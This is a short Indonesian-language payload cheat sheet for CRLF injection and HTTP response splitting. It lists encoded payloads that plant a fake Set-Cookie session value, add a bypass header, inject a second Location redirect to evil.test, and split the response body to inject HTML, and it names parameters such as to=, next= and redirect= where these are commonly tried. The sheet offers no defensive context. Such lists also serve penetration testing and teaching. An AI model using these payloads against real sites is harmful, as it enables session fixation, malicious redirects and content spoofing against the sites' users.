# Payload dan tempat injeksi

- Cookie palsu: `x%0d%0aSet-Cookie:sid%3Dpalsu%3B%20Path%3D%2F`
- Header kustom: `x%0d%0aX-Bypass:%201`
- Redirect ganda: `/ok%0d%0aLocation:%20https://evil.test`
- Body splitting (bila header dipakai mentah): `x%0d%0a%0d%0a<h1>palsu</h1>`
Tempat umum: `to=`, `next=`, `return=`, `redirect=`, parameter email pada header konfirmasi, nama berkas unduhan.
